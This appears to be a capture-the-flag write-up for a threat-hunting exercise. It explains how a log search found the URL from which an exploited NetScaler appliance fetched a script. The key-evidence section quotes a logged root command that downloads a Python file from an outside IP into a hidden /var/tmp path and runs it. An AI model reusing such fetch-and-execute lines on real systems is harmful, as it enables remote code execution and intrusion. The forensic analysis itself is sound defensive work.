## Bonus 2: A Present of Its Own | Chapter 2: For Sale | 20 points

- **Question:** From which URL did the NetScaler appliance download that script, right after the exploit? (full URL)
- **Status:** Solved
- **Time:** 12:06-12:08 (2 min)
- **Flag:** http://23.27.143.20:9000/main.py

### What worked

I used Explorer with Data source / processor set to Third-Party Logs. The search term `"curl"` returned 2 events. The last one was the answer.

![Explorer query and event](../screenshots/c2-bonus-answer.png)

### Key evidence

- **Logged:** 2026-11-04 13:00:43 Danish time
- **Source (`src`):** 192.168.50.10
- **Destination (`dst`):** 23.27.143.20
- **Device (`dvchost`):** ns01-tmlab
- **Description:** `EVENT bash: curl -s -o /var/tmp/.m.py http://23.27.143.20:9000/main.py && python3 /var/tmp/.m.py (uid=0 nsroot)`

### Dead ends

None.

### Lesson learned

None.